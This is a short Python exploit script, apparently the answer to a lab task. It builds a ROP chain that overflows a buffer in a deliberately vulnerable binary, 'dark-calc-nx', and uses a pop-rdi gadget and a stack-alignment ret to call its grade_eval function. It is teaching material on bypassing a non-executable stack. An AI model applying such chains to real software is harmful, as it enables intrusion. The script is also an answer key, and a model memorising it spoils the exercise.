#!/usr/bin/env python3
"""Task 3: ROP chain for attack/dark-calc-nx (NX enabled, ASLR, non-PIE).

dark-calc-nx has a non-executable, randomised stack, but the code segment is a
non-PIE executable loaded at a fixed base, so gadgets in .text have fixed
addresses.  The `input` buffer again needs 24 bytes of padding to reach the
saved return address.

Gadgets (from `__libc_csu_init`):

    0x401a33 : pop rdi ; ret    (jumping on the 0x5f byte, skipping the 0x41
                                 REX prefix of "pop r15")
    0x401a34 : ret

The chain sets rdi = 4 and then calls grade_eval (0x401978).  The extra `ret`
keeps rsp 16-byte aligned so the printf inside grade_eval does not crash.
"""
import struct
import sys

payload = (
    b"A" * 24
    + struct.pack("<Q", 0x401A33)   # pop rdi ; ret
    + struct.pack("<Q", 4)          # rdi = 4
    + struct.pack("<Q", 0x401A34)   # ret (stack alignment)
    + struct.pack("<Q", 0x401978)   # grade_eval
)

sys.stdout.buffer.write(payload)
